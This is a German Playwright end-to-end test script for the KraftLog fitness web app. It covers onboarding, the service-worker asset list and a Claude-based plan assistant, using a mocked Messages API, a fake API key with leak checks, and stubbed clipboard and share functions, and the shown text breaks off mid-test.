// KraftLog – End-to-End-Test der echten Nutzerreise (leere Datenbank → Onboarding → … → Plan-Assistent offline).
//
// Nutzung:
//   node /home/user/kraftlog-dev/e2e.mjs [--dark] [--port 8765] [--out /pfad] [--headed]
//
// Erwartet den laufenden Dev-Server (http://127.0.0.1:8765/index.html). Jeder Lauf startet mit einem frischen
// Browser-Kontext, also mit leerer IndexedDB. Schlägt fehl bei jeder fehlgeschlagenen Prüfung, jedem
// console.error / pageerror, jeder fehlgeschlagenen oder fehlerhaften (>= 400) Anfrage an den Dev-Server und bei
// Abweichungen zwischen sw.js-ASSETS und den Dateien der App.
// Screenshots der wichtigsten Schritte: <out>/<light|dark>/NN-name.png (bei Fehler zusätzlich FAIL-*.png).
import { createRequire } from 'node:module';
import fs from 'node:fs';
import path from 'node:path';
import assert from 'node:assert/strict';

const { chromium } = createRequire(import.meta.url)('playwright');

// ---------------------------------------------------------------------------------------------------------------
// Optionen
// ---------------------------------------------------------------------------------------------------------------
const args = process.argv.slice(2);
const opt = { dark: false, port: 8765, out: '/tmp/claude-0/s/388964420771/scratchpad/e2e', headed: false };
for (let i = 0; i < args.length; i++) {
  const a = args[i];
  if (a === '--dark') opt.dark = true;
  else if (a === '--port') opt.port = Number(args[++i]);
  else if (a === '--out') opt.out = args[++i];
  else if (a === '--headed') opt.headed = true;
  else { console.error('Unbekannte Option: ' + a); process.exit(2); }
}
const APP_DIR = '/home/user/kraftlog';
const ORIGIN = `http://127.0.0.1:${opt.port}`;
const APP = `${ORIGIN}/index.html`;
const OUT = path.join(opt.out, opt.dark ? 'dark' : 'light');
fs.rmSync(OUT, { recursive: true, force: true });
fs.mkdirSync(OUT, { recursive: true });

const API_KEY = 'sk-ant-api03-e2e-FAKE-key-0000000000000000000000';
const t0 = Date.now();

// ---------------------------------------------------------------------------------------------------------------
// Testdaten
// ---------------------------------------------------------------------------------------------------------------

/** Plan, den „Claude“ in Modus A (Claude-App) als JSON-Block liefert. „Cable Y-Raise“ ist nicht im Katalog. */
const PLAN_A = {
  name: 'Ober/Unter – Muskelaufbau 4×',
  description: 'Vier Einheiten pro Woche im Ober-/Unterkörper-Wechsel. Jede Muskelgruppe wird zweimal pro Woche mit 10–14 harten Sätzen trainiert.',
  progression: 'Doppelte Progression: Erreichst du in allen Sätzen das obere Ende der Wiederholungen, erhöhst du beim nächsten Mal um 2,5 kg (Isolationsübungen 1–2 kg). Alle 6 Wochen eine leichtere Woche mit etwa der Hälfte der Sätze.',
  notes: 'Vor den Grundübungen 2–3 Aufwärmsätze. Die letzten 1–2 Wiederholungen sollen schwer sein, aber sauber bleiben.',
  days: [
    { name: 'Oberkörper A', focus: 'Brust, Rücken – schwer', exercises: [
      { name: 'Bankdrücken', sets: 3, repsMin: 6, repsMax: 8, restSec: 150, note: 'Start bei ca. 60 kg', muscle: 'brust', equipment: 'langhantel' },
      { name: 'Rudern vorgebeugt (Langhantel)', sets: 3, repsMin: 8, repsMax: 10, restSec: 120, note: '', muscle: 'ruecken', equipment: 'langhantel' },
      { name: 'Schrägbankdrücken (Kurzhantel)', sets: 3, repsMin: 8, repsMax: 12, restSec: 90, note: '', muscle: 'brust', equipment: 'kurzhantel' },
      { name: 'Latzug breit', sets: 3, repsMin: 10, repsMax: 12, restSec: 90, note: '', muscle: 'ruecken', equipment: 'kabel' },
      { name: 'Seitheben', sets: 3, repsMin: 12, repsMax: 15, restSec: 60, note: '', muscle: 'schultern', equipment: 'kurzhantel' },
      { name: 'Cable Y-Raise', sets: 2, repsMin: 12, repsMax: 15, restSec: 60, note: 'leichtes Gewicht, Daumen nach oben', muscle: 'schultern', equipment: 'kabel' },
    ] },
    { name: 'Unterkörper A', focus: 'Beine – Kniebeuge', exercises: [
      { name: 'Kniebeuge', sets: 3, repsMin: 6, repsMax: 8, restSec: 180, note: '', muscle: 'quadrizeps', equipment: 'langhantel' },
      { name: 'Rumänisches Kreuzheben', sets: 3, repsMin: 8, repsMax: 10, restSec: 120, note: '', muscle: 'beinbeuger', equipment: 'langhantel' },
      { name: 'Beinpresse', sets: 3, repsMin: 10, repsMax: 12, restSec: 90, note: '', muscle: 'quadrizeps', equipment: 'maschine' },
      { name: 'Beinbeuger liegend', sets: 3, repsMin: 10, repsMax: 12, restSec: 60, note: '', muscle: 'beinbeuger', equipment: 'maschine' },
      { name: 'Wadenheben stehend', sets: 3, repsMin: 12, repsMax: 15, restSec: 60, note: '', muscle: 'waden', equipment: 'maschine' },
    ] },
    { name: 'Oberkörper B', focus: 'Schultern, Rücken, Arme', exercises: [
      { name: 'Schulterdrücken (Kurzhantel)', sets: 3, repsMin: 8, repsMax: 10, restSec: 120, note: '', muscle: 'schultern', equipment: 'kurzhantel' },
      { name: 'Klimmzüge', sets: 3, repsMin: 6, repsMax: 10, restSec: 120, note: '', muscle: 'ruecken', equipment: 'koerpergewicht' },
      { name: 'Kabelrudern', sets: 3, repsMin: 10, repsMax: 12, restSec: 90, note: '', muscle: 'ruecken', equipment: 'kabel' },
      { name: 'Butterfly', sets: 3, repsMin: 12, repsMax: 15, restSec: 60, note: '', muscle: 'brust', equipment: 'maschine' },
      { name: 'Bizepscurls (SZ-Stange)', sets: 3, repsMin: 10, repsMax: 12, restSec: 60, note: '', muscle: 'bizeps', equipment: 'sz' },
      { name: 'Trizepsdrücken am Kabel', sets: 3, repsMin: 10, repsMax: 12, restSec: 60, note: '', muscle: 'trizeps', equipment: 'kabel' },
    ] },
    { name: 'Unterkörper B', focus: 'Hintere Kette', exercises: [
      { name: 'Kreuzheben', sets: 3, repsMin: 5, repsMax: 5, restSec: 180, note: '', muscle: 'ruecken', equipment: 'langhantel' },
      { name: 'Bulgarische Kniebeuge', sets: 3, repsMin: 8, repsMax: 10, restSec: 90, note: 'pro Bein', muscle: 'quadrizeps', equipment: 'kurzhantel' },
      { name: 'Beinstrecker', sets: 3, repsMin: 12, repsMax: 15, restSec: 60, note: '', muscle: 'quadrizeps', equipment: 'maschine' },
      { name: 'Hip Thrust', sets: 3, repsMin: 8, repsMax: 12, restSec: 90, note: '', muscle: 'gesaess', equipment: 'langhantel' },
      { name: 'Hängendes Beinheben', sets: 3, repsMin: 10, repsMax: 15, restSec: 60, note: '', muscle: 'bauch', equipment: 'koerpergewicht' },
    ] },
  ],
};

/** Realistische Antwort aus der Claude-App (Markdown + JSON-Block am Ende). */
const CLAUDE_APP_ANSWER = `Danke für die ausführlichen Angaben, Max! Mit 4 Tagen à 60 Minuten im Studio passt ein **Ober-/Unterkörper-Split** perfekt: Jede Muskelgruppe bekommt zweimal pro Woche einen Reiz, und du hast genug Zeit für die Grundübungen.

**Oberkörper A** – Bankdrücken 3 × 6–8 (2:30 Pause), Langhantelrudern 3 × 8–10, Schrägbankdrücken mit Kurzhanteln 3 × 8–12, Latzug 3 × 10–12, Seitheben 3 × 12–15, Cable Y-Raise 2 × 12–15
**Unterkörper A** – Kniebeuge 3 × 6–8, Rumänisches Kreuzheben 3 × 8–10, Beinpresse 3 × 10–12, Beinbeuger 3 × 10–12, Wadenheben 3 × 12–15
**Oberkörper B** – Schulterdrücken 3 × 8–10, Klimmzüge 3 × 6–10, Kabelrudern 3 × 10–12, Butterfly 3 × 12–15, SZ-Curls und Trizepsdrücken je 3 × 10–12
**Unterkörper B** – Kreuzheben 3 × 5, Bulgarische Kniebeuge 3 × 8–10, Beinstrecker 3 × 12–15, Hip Thrust 3 × 8–12, Hängendes Beinheben 3 × 10–15

**Progression:** Doppelte Progression – wenn du in allen Sätzen das obere Ende schaffst, legst du 2,5 kg drauf.

\`\`\`json
${JSON.stringify(PLAN_A, null, 2)}
\`\`\`

Viel Erfolg – und melde dich, wenn du etwas anpassen möchtest!`;

/** Plan, den Claude in Modus B per Werkzeug propose_plan vorschlägt. */
const PLAN_B = {
  name: 'Ganzkörper 4× – schulterfreundlich',
  description: '4 Tage Ober-/Unterkörper mit schulterfreundlichen Druckübungen.',
  progression: 'Doppelte Progression; nach 5 Wochen eine Deload-Woche.',
  notes: 'Vor jeder Einheit 5–10 Min. aufwärmen.',
  days: [
    { name: 'Oberkörper A', focus: 'Brust, Rücken', exercises: [
      { name: 'Bankdrücken (Langhantel)', sets: 4, repsMin: 6, repsMax: 8, restSec: 150, note: 'Start: 62,5 kg', muscle: 'brust', equipment: 'langhantel' },
      { name: 'Latzug (breit)', sets: 4, repsMin: 8, repsMax: 12, restSec: 120, note: '', muscle: 'ruecken', equipment: 'kabel' },
    ] },
    { name: 'Unterkörper A', focus: 'Beine', exercises: [
      { name: 'Kniebeuge (Langhantel)', sets: 4, repsMin: 5, repsMax: 8, restSec: 180, note: '', muscle: 'quadrizeps', equipment: 'langhantel' },
      { name: 'Beinbeuger sitzend', sets: 3, repsMin: 10, repsMax: 12, restSec: 90, note: '', muscle: 'beinbeuger', equipment: 'maschine' },
    ] },
    { name: 'Oberkörper B', focus: 'Schultern, Arme', exercises: [
      { name: 'Schulterpresse (Maschine)', sets: 3, repsMin: 8, repsMax: 10, restSec: 120, note: '', muscle: 'schultern', equipment: 'maschine' },
      { name: 'Seitheben am Kabel', sets: 4, repsMin: 12, repsMax: 15, restSec: 60, note: '', muscle: 'schultern', equipment: 'kabel' },
    ] },
    { name: 'Unterkörper B', focus: 'Hintere Kette', exercises: [
      { name: 'Hip Thrust (Langhantel)', sets: 4, repsMin: 8, repsMax: 12, restSec: 90, note: '', muscle: 'gesaess', equipment: 'langhantel' },
      { name: 'Wadenheben sitzend', sets: 4, repsMin: 12, repsMax: 15, restSec: 60, note: '', muscle: 'waden', equipment: 'maschine' },
      // Halteübungen: Sekunden (bis 600) – und ein Vorschlag im alten Format (1 Wdh., Dauer im Hinweis)
      { name: 'Unterarmstütz (Plank)', sets: 3, repsMin: 45, repsMax: 120, restSec: 60, note: '', muscle: 'bauch', equipment: 'koerpergewicht' },
      { name: 'Seitstütz', sets: 2, repsMin: 1, repsMax: 1, restSec: 45, note: '20–30 Sekunden pro Seite', muscle: 'bauch', equipment: 'koerpergewicht' },
    ] },
  ],
};

const apiMsg = (id, content, stop = 'end_turn') => ({
  id, type: 'message', role: 'assistant', model: 'claude-opus-5-5', content, stop_reason: stop, stop_sequence: null,
  usage: { input_tokens: 1800, output_tokens: 420 },
});
const MSG_QUESTION = apiMsg('msg_e2e_1', [
  { type: 'thinking', thinking: '', signature: 'sig-e2e-AAA' },
  { type: 'text', text: 'Hi Max! Bevor ich loslege, eine kurze Frage:\n\n1. Hast du **Beschwerden** an Schulter oder Rücken, auf die ich achten soll?' },
]);
const MSG_PLAN = apiMsg('msg_e2e_2', [
  { type: 'thinking', thinking: '', signature: 'sig-e2e-BBB' },
  { type: 'text', text: 'Danke! Ich setze auf einen **Ober-/Unterkörper-Split**. Überkopfdrücken ersetze ich durch die Maschine – die ist schulterfreundlicher.' },
  { type: 'tool_use', id: 'toolu_e2e_1', name: 'propose_plan', input: PLAN_B },
], 'tool_use');
// Serverseitiger Modellwechsel mitten in der Antwort (Streaming): Der Teil vor dem fallback-Block bleibt im Inhalt,
// das Ersatzmodell setzt den Text fort.
const FALLBACK_BLOCK = { type: 'fallback', from: { model: 'claude-opus-5-5' }, to: { model: 'claude-opus-5' }, trigger: { type: 'refusal', category: null } };
const MSG_FOLLOWUP = { ...apiMsg('msg_e2e_3', [
  { type: 'thinking', thinking: '', signature: 'sig-e2e-CCC-pre' },
  { type: 'text', text: 'Klar! Bizeps ergänze ich am ' },
  { type: 'tool_use', id: 'toolu_e2e_pre', name: 'propose_plan', input: PLAN_B },
  FALLBACK_BLOCK,
  { type: 'thinking', thinking: '', signature: 'sig-e2e-CCC' },
  { type: 'text', text: '**Oberkörper B** mit 3 × 10–12 Hammercurls.' },
]), model: 'claude-opus-5' };
const MSG_THANKS = apiMsg('msg_e2e_4', [
  { type: 'thinking', thinking: '', signature: 'sig-e2e-DDD' },
  { type: 'text', text: 'Gern! Viel Erfolg beim Training.' },
]);

/** Antwort als Server-Sent Events, wie sie die Messages API beim Streamen liefert. */
function sseBody(msg) {
  const out = [];
  const ev = (type, data) => out.push(`event: ${type}\ndata: ${JSON.stringify({ type, ...data })}\n\n`);
  const chunks = (str, n) => { const size = Math.max(1, Math.ceil(str.length / n)); const r = []; for (let i = 0; i < str.length; i += size) r.push(str.slice(i, i + size)); return r; };
  ev('message_start', { message: { ...msg, content: [], stop_reason: null, stop_sequence: null, usage: { ...msg.usage, output_tokens: 1 } } });
  ev('ping', {});
  msg.content.forEach((b, index) => {
    if (b.type === 'text') {
      ev('content_block_start', { index, content_block: { type: 'text', text: '' } });
      for (const t of chunks(b.text, 3)) ev('content_block_delta', { index, delta: { type: 'text_delta', text: t } });
    } else if (b.type === 'thinking') {
      ev('content_block_start', { index, content_block: { type: 'thinking', thinking: '', signature: '' } });
      if (b.thinking) ev('content_block_delta', { index, delta: { type: 'thinking_delta', thinking: b.thinking } });
      ev('content_block_delta', { index, delta: { type: 'signature_delta', signature: b.signature } });
    } else if (b.type === 'tool_use') {
      ev('content_block_start', { index, content_block: { type: 'tool_use', id: b.id, name: b.name, input: {} } });
      for (const j of chunks(JSON.stringify(b.input), 4)) ev('content_block_delta', { index, delta: { type: 'input_json_delta', partial_json: j } });
    } else {
      ev('content_block_start', { index, content_block: b });
    }
    ev('content_block_stop', { index });
  });
  ev('message_delta', { delta: { stop_reason: msg.stop_reason, stop_sequence: null }, usage: { output_tokens: msg.usage.output_tokens } });
  ev('message_stop', {});
  return out.join('');
}

// ---------------------------------------------------------------------------------------------------------------
// Browser
// ---------------------------------------------------------------------------------------------------------------
const browser = await chromium.launch({ headless: !opt.headed });
const context = await browser.newContext({
  viewport: { width: 390, height: 844 }, deviceScaleFactor: 2, isMobile: true, hasTouch: true,
  colorScheme: opt.dark ? 'dark' : 'light', locale: 'de-DE', timezoneId: 'Europe/Berlin',
  userAgent: 'Mozilla/5.0 (iPhone; CPU iPhone OS 18_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.0 Mobile/15E148 Safari/604.1',
  serviceWorkers: 'block',
});

// Stubs: Claude-App öffnen, Zwischenablage, Teilen-Menü (iOS).
await context.addInitScript(() => {
  // CSP-Verstöße mitschreiben (zusätzlich zu den console.error-Meldungen des Browsers).
  window.__csp = [];
  document.addEventListener('securitypolicyviolation', (e) => window.__csp.push(`${e.effectiveDirective} ${e.blockedURI}`));
  window.__opened = [];
  window.open = (url) => { window.__opened.push(String(url)); return null; };
  window.__clip = '';
  const clipboard = {
    writeText: async (t) => { window.__clip = String(t); },
    readText: async () => window.__clip,
  };
  Object.defineProperty(navigator, 'clipboard', { configurable: true, get: () => clipboard });
  window.__shared = null;
  Object.defineProperty(navigator, 'canShare', { configurable: true, value: (d) => !!(d && Array.isArray(d.files) && d.files.length) });
  Object.defineProperty(navigator, 'share', {
    configurable: true,
    value: async (d) => {
      const f = d && d.files && d.files[0];
      if (!f) throw new TypeError('Keine Datei');
      window.__shared = { name: f.name, type: f.type, text: await f.text() };
    },
  });
});

const page = await context.newPage();
page.setDefaultTimeout(10000);
page.setDefaultNavigationTimeout(15000);

const problems = [];
let currentStep = '(Start)';
page.on('console', (m) => {
  if (m.type() === 'error') problems.push(`[${currentStep}] console.error: ${m.text()}`);
  // Der API-Schlüssel darf nie in der Konsole landen (egal welche Stufe).
  if (m.text().includes(API_KEY) || /sk-ant-api03-e2e/.test(m.text())) problems.push(`[${currentStep}] API-Schlüssel in console.${m.type()}`);
});
// Der API-Schlüssel darf nur an api.anthropic.com gehen – und nie in einer URL stehen.
page.on('request', (r) => {
  const hd = r.headers();
  const carries = [hd['x-api-key'], hd.authorization].some((v) => v && v.includes(API_KEY));
  if (r.url().includes(API_KEY)) problems.push(`[${currentStep}] API-Schlüssel in URL: ${new URL(r.url()).origin}`);
  if (carries && new URL(r.url()).origin !== 'https://api.anthropic.com') problems.push(`[${currentStep}] API-Schlüssel an fremden Host: ${new URL(r.url()).origin}`);
});
page.on('pageerror', (e) => problems.push(`[${currentStep}] pageerror: ${e.stack || e.message}`));
const sameOriginPaths = new Set();
page.on('request', (r) => {
  const u = new URL(r.url());
  if (u.origin === ORIGIN) sameOriginPaths.add(u.pathname);
});
page.on('requestfailed', (r) => {
  const u = new URL(r.url());
  if (u.origin === ORIGIN) problems.push(`[${currentStep}] Anfrage fehlgeschlagen: ${u.pathname} (${r.failure() && r.failure().errorText})`);
});
page.on('response', (r) => {
  const u = new URL(r.url());
  if (u.origin === ORIGIN && r.status() >= 400) problems.push(`[${currentStep}] HTTP ${r.status()}: ${u.pathname}`);
});
page.on('popup', (p) => problems.push(`[${currentStep}] unerwartetes Popup: ${p.url()}`));

// Mock der Messages API (Modus B und Schlüsseltest).
const apiCalls = [];
const CORS = {
  'access-control-allow-origin': '*', 'access-control-allow-headers': '*',
  'access-control-allow-methods': 'GET, POST, OPTIONS', 'access-control-expose-headers': '*',
};
await context.route('https://api.anthropic.com/**', async (route) => {
  const req = route.request();
  if (req.method() === 'OPTIONS') return route.fulfill({ status: 204, headers: CORS });
  const body = JSON.parse(req.postData() || '{}');
  const headers = await req.allHeaders();
  apiCalls.push({ url: req.url(), headers, body });
  let res;
  const sys = JSON.stringify(body.system || '');
  const msgs = body.messages || [];
  const last = msgs[msgs.length - 1];
  const lastHasToolResult = last && Array.isArray(last.content) && last.content.some((b) => b.type === 'tool_result');
  const lastText = last ? (typeof last.content === 'string' ? last.content : (last.content || []).filter((b) => b.type === 'text').map((b) => b.text).join(' ')) : '';
  if (sys.includes('Verbindungstest')) {
    res = apiMsg('msg_e2e_test', [{ type: 'text', text: 'OK' }]);
  } else if (/Danke/.test(lastText)) {
    res = MSG_THANKS;
  } else if (msgs.length === 1) {
    res = MSG_QUESTION;
  } else if (lastHasToolResult) {
    res = MSG_FOLLOWUP;
  } else {
    res = MSG_PLAN;
  }
  if (body.stream) {
    return route.fulfill({ status: 200, headers: { ...CORS, 'content-type': 'text/event-stream; charset=utf-8', 'cache-control': 'no-cache', 'request-id': 'req_e2e' }, body: sseBody(res) });
  }
  return route.fulfill({ status: 200, headers: { ...CORS, 'content-type': 'application/json', 'request-id': 'req_e2e' }, body: JSON.stringify(res) });
});

// ---------------------------------------------------------------------------------------------------------------
// Hilfsfunktionen
// ---------------------------------------------------------------------------------------------------------------
let shotNo = 0;
async function shot(name) {
  const file = path.join(OUT, `${String(++shotNo).padStart(2, '0')}-${name}.png`);
  await page.screenshot({ path: file, animations: 'disabled', caret: 'hide' });
  return file;
}

async function step(name, fn) {
  currentStep = name;
  const s = Date.now();
  try {
    await fn();
    if (problems.length) throw new Error('Fehler im Browser:\n  ' + problems.join('\n  '));
  } catch (err) {
    console.log(`✗ ${name}`);
    try { await page.screenshot({ path: path.join(OUT, `FAIL-${name.replace(/[^a-z0-9]+/gi, '_')}.png`) }); } catch { /* egal */ }
    console.error('\n' + (err && err.stack ? err.stack : err));
    if (problems.length) console.error('\nBrowser-Fehler:\n  ' + problems.join('\n  '));
    console.error(`\nURL: ${page.url()}`);
    await browser.close();
    process.exit(1);
  }
  console.log(`✓ ${name} (${Date.now() - s} ms)`);
}

/** Wartet, bis location.hash zum Muster passt. */
async function expectHash(re) {
  try {
    await page.waitForFunction((src) => new RegExp(src).test(location.hash), re.source, { timeout: 10000 });
  } catch {
    throw new Error(`Hash passt nicht zu ${re}: ${await page.evaluate(() => location.hash)}`);
  }
  return page.evaluate(() => location.hash);
}

/**
 * Liest den Store im Browser (gleiche Modulinstanz wie die App).
 * Die App hat eine strenge CSP ohne 'unsafe-eval' – new Function() im Seitenkontext ist daher verboten. Ein
 * String-Ausdruck an page.evaluate läuft dagegen über das DevTools-Protokoll und unterliegt der CSP nicht.
 */
function db(fn, arg) {
  return page.evaluate(`(async () => {
    const { store } = await import('/js/store.js');
    return (${fn.toString()})(store, ${JSON.stringify(arg === undefined ? null : arg)});
  })()`);
}

/** Wartet, bis alle IndexedDB-Schreibvorgänge der App abgeschlossen sind. */
async function flushDb() {
  await page.evaluate(async () => { const { store } = await import('/js/store.js'); await store.flush(); });
}

/** Wartet auf eine Bedingung im Store (Abfrage aus Node, ohne eval im Seitenkontext). */
async function waitDb(fn, arg, what = 'Store-Bedingung') {
  const until = Date.now() + 10000;
  for (;;) {
    if (await db(fn, arg)) return;
    if (Date.now() > until) throw new Error(`Zeitüberschreitung: ${what}`);
    await new Promise((r) => setTimeout(r, 100));
  }
}

/** Offenes Sheet/Dialog mit Titel. */
const dialog = (title) => page.locator(`.sheet-wrap.open .sheet[aria-label="${title}"]`);

async function expectNoOpenSheet() {
  await page.locator('.sheet-wrap.open').waitFor({ state: 'detached' });
}

const tab = (key) => page.locator(`.tabbar a.tab[href="#/${key}"], a.tab[href="#/${key}"]`).first();
const toastWith = (text) => page.locator('.toast', { hasText: text }).first();

function todayKey(offset = 0) {
  const d = new Date(Date.now() + offset * 86400000);
  // Europe/Berlin wie im Browser-Kontext
  return new Intl.DateTimeFormat('sv-SE', { timeZone: 'Europe/Berlin' }).format(d);
}

// ---------------------------------------------------------------------------------------------------------------
// 0. sw.js: ASSETS == Dateien der App
// ---------------------------------------------------------------------------------------------------------------
const swSrc = fs.readFileSync(path.join(APP_DIR, 'sw.js'), 'utf8');
const assetsSrc = swSrc.match(/const ASSETS\s*=\s*\[([\s\S]*?)\];/);
assert.ok(assetsSrc, 'ASSETS in sw.js nicht gefunden');
const ASSETS = [...assetsSrc[1].matchAll(/'([^']+)'/g)].map((m) => m[1]);

await step('sw.js ASSETS vollständig', async () => {
  const listed = new Set(ASSETS.map((a) => a.replace(/^\.\//, '')));
  assert.equal(listed.size, ASSETS.length, 'ASSETS enthält Duplikate');
  const walk = (dir) => fs.readdirSync(dir, { withFileTypes: true }).flatMap((d) => {
    const p = path.join(dir, d.name);
    return d.isDirectory() ? walk(p) : [path.relative(APP_DIR, p)];
  });
  const onDisk = walk(APP_DIR).filter((f) => !/(^|\/)\./.test(f) && f !== 'sw.js' && !f.endsWith('.md'));
  const missingInAssets = onDisk.filter((f) => !listed.has(f));
  const missingOnDisk = [...listed].filter((f) => f !== '' && !fs.existsSync(path.join(APP_DIR, f)));
  assert.deepEqual(missingInAssets, [], 'Dateien fehlen in sw.js ASSETS');
  assert.deepEqual(missingOnDisk, [], 'ASSETS-Einträge ohne Datei');
  assert.ok(listed.has('') || listed.has('index.html'), 'Startseite fehlt in ASSETS');
  for (const must of ['css/coach.css', 'vendor/anthropic-sdk.js', 'manifest.webmanifest', 'icons/icon-192.png']) {
    assert.ok(listed.has(must), `${must} fehlt in ASSETS`);
  }
});

// ---------------------------------------------------------------------------------------------------------------
// 1. Erststart & Onboarding
// ---------------------------------------------------------------------------------------------------------------
await step('Erststart mit leerer Datenbank → Willkommen', async () => {
  await page.goto(APP);
  await expectHash(/^#\/welcome$/);
  await page.locator('.pr-brand', { hasText: 'KraftLog' }).waitFor();
  const st = await db((store) => ({
    onboarded: store.getMeta('onboarded'),
    n: ['workouts', 'plans', 'foodLog', 'foods', 'bodyweight', 'exercises'].reduce((s, c) => s + store.all(c).length, 0),
  }));
  assert.equal(st.onboarded, null, 'onboarded sollte leer sein');
  assert.equal(st.n, 0, 'Datenbank ist nicht leer');
  assert.equal(await page.locator('a.tab').first().isVisible(), false, 'Tab-Leiste sollte im Onboarding verborgen sein');
  await page.getByRole('button', { name: 'Sicherung wiederherstellen' }).waitFor();
  await shot('welcome');
});

await step('Onboarding Schritt 2: Über dich', async () => {
  await page.locator('.pr-ob-next', { hasText: 'Profil einrichten' }).click();
  await page.locator('.pr-ob-title', { hasText: 'Über dich' }).waitFor();
  // Ohne Geschlecht geht es nicht weiter
  await page.locator('.pr-ob-next').click();
  await page.locator('.pr-sex-row.missing').waitFor();
  await page.locator('input.pr-inline-input[aria-label="Vorname"]').fill('Max');
  await page.locator('.pr-seg .segment', { hasText: 'Männlich' }).click();
  await page.locator('.pr-sex-row:not(.missing)').waitFor();
  const by = page.getByLabel('Geburtsjahr', { exact: true });
  await by.fill('1992');
  await by.press('Enter');
  await page.locator('.pr-stepper-row .list-row-subtitle', { hasText: /Jahre$/ }).waitFor();
  const hc = page.getByLabel('Größe in cm', { exact: true });
  await hc.fill('182');
  await hc.press('Enter');
  const wk = page.getByLabel('Gewicht in kg', { exact: true });
  await wk.fill('82,5');
  await wk.press('Enter');
  // Mehr/Weniger-Knöpfe
  const wRow = page.locator('.pr-stepper-row', { has: wk });
  await wRow.getByRole('button', { name: 'Mehr' }).click();
  await wRow.getByRole('button', { name: 'Weniger' }).click();
  assert.equal(await wk.inputValue(), '82,5');
  await shot('onboarding-about');
  await page.locator('.pr-ob-next', { hasText: 'Weiter' }).click();
});

await step('Onboarding Schritt 3: Ziel', async () => {
  await page.locator('.pr-ob-title', { hasText: 'Dein Ziel' }).waitFor();
  await page.locator('.pr-ob-next').click();
  await page.locator('.pr-q.missing').nth(2).waitFor(); // alle drei Fragen markiert
  assert.equal(await page.locator('.pr-q.missing').count(), 3);
  await page.locator('.pr-opt', { hasText: 'Muskelaufbau' }).click();
  await page.locator('.pr-tile', { hasText: 'Fortgeschritten' }).click();
  await page.locator('.pr-radio-row').filter({ has: page.locator('.list-row-title', { hasText: /^Aktiv$/ }) }).click();
  assert.equal(await page.locator('.pr-q.missing').count(), 0);
  assert.equal(await page.locator('.pr-opt.selected').count(), 1);
  await shot('onboarding-goal');
  await page.locator('.pr-ob-next', { hasText: 'Weiter' }).click();
});

await step('Onboarding Schritt 4: Training', async () => {
  await page.locator('.pr-ob-title', { hasText: 'Dein Training' }).waitFor();
  await page.locator('.pr-num[aria-label="4 Tage"]').click();
  await page.locator('.pr-num[aria-label="60 Minuten"]').click();
  await page.locator('.pr-opt', { hasText: 'Fitnessstudio' }).click();
  await page.locator('.pr-num.selected[aria-label="4 Tage"]').waitFor();
  await shot('onboarding-training');
  await page.locator('.pr-ob-next', { hasText: 'Los geht’s' }).click();
});

await step('Onboarding abgeschlossen: Profil gespeichert', async () => {
  await page.locator('.pr-ob-title', { hasText: 'Alles bereit, Max!' }).waitFor();
  const st = await db((store) => ({ p: store.profile(), onboarded: store.getMeta('onboarded'), bw: store.all('bodyweight') }));
  assert.equal(st.onboarded, true);
  const p = st.p;
  assert.deepEqual(
    { name: p.name, sex: p.sex, birthYear: p.birthYear, heightCm: p.heightCm, weightKg: p.weightKg, goal: p.goal, experience: p.experience, activity: p.activity, trainingDays: p.trainingDays, sessionMinutes: p.sessionMinutes, equipment: p.equipment },
    { name: 'Max', sex: 'm', birthYear: 1992, heightCm: 182, weightKg: 82.5, goal: 'aufbau', experience: 'fortgeschritten', activity: 'mittel', trainingDays: 4, sessionMinutes: 60, equipment: 'studio' });
  assert.equal(st.bw.length, 1, 'Gewicht vom Onboarding fehlt');
  assert.equal(st.bw[0].kg, 82.5);
  assert.equal(st.bw[0].date, todayKey());
  // Kalorienziel wird angezeigt
  const kcal = await page.locator('.pr-done-stat strong').first().textContent();
  assert.match(kcal, /^\d\.?\d{3}$/, 'kcal pro Tag fehlt: ' + kcal);
  await shot('onboarding-done');
});

// ---------------------------------------------------------------------------------------------------------------
// 2. Claude-Trainer Modus A (Claude-App, ohne API-Schlüssel)
// ---------------------------------------------------------------------------------------------------------------
await step('Claude-Trainer Modus A: Fragebogen → Claude öffnen', async () => {
  await page.getByRole('button', { name: 'Plan mit Claude erstellen' }).click();
  await expectHash(/^#\/plans\/coach$/);
  await page.locator('.co-cta-main').waitFor();
  assert.equal(await page.locator('.co-cta-chat').count(), 0, 'Chat-Knopf ohne API-Schlüssel sichtbar');
  // Fragebogen ist aus dem Profil vorbelegt
  await page.locator('.co-goal.selected').waitFor();
  assert.match(await page.locator('.co-field-value').first().textContent(), /4 Tage/);
  await page.locator('.co-textarea').first().fill('Rechte Schulter zwickt manchmal bei Überkopfdrücken.');
  await shot('coach-form');
  await page.locator('.co-cta-main').click();
  await expectHash(/^#\/plans\/coach\/claude$/);
  const st = await page.evaluate(() => ({ opened: window.__opened, clip: window.__clip }));
  assert.equal(st.opened.length, 1, 'Claude wurde nicht geöffnet');
  assert.match(st.opened[0], /^https:\/\/claude\.ai\/new/);
  assert.ok(st.clip.length > 500, 'Anfrage nicht in die Zwischenablage kopiert');
  assert.match(st.clip, /KraftLog/);
  assert.match(st.clip, /Rechte Schulter zwickt/);
  assert.match(st.clip, /Fitnessstudio|Studio/);
  await page.locator('.co-paste-btn').waitFor();
  await shot('coach-handoff');
});

let planAId;
await step('Claude-Trainer Modus A: Antwort einfügen → Vorschau → speichern', async () => {
  // Nutzer kopiert Claudes Antwort in der Claude-App
  await page.evaluate((t) => { window.__clip = t; }, CLAUDE_APP_ANSWER);
  await page.locator('.co-paste-btn', { hasText: 'Aus Zwischenablage einfügen' }).click();
  await expectHash(/^#\/plans\/coach\/preview$/);
  await page.getByText('Plan von Claude erkannt').waitFor();
  assert.equal(await page.getByLabel('Name des Plans').inputValue(), PLAN_A.name);
  await page.getByText('1 Übung kennt KraftLog noch nicht').waitFor();
  assert.equal(await page.locator('.co-ex-flag').count(), 1, 'nur „Cable Y-Raise“ ist unbekannt');
  assert.match(await page.locator('.co-ex.unknown .co-ex-name').first().textContent(), /Cable Y-Raise/);
  await shot('coach-preview');
  await page.getByRole('button', { name: 'Plan speichern & aktivieren' }).click();
  const hash = await expectHash(/^#\/plans\/[^/]+$/);
  planAId = decodeURIComponent(hash.split('/')[2]);
  const st = await db((store, id) => {
    const p = store.get('plans', id);
    return {
      active: store.getMeta('activePlanId'), name: p && p.name, source: p && p.source,
      days: p ? p.days.map((d) => ({ name: d.name, ids: d.exercises.map((e) => e.exerciseId), sets: d.exercises.map((e) => e.sets) })) : [],
      custom: store.all('exercises').map((e) => ({ id: e.id, name: e.name, muscle: e.muscle, equipment: e.equipment })),
    };
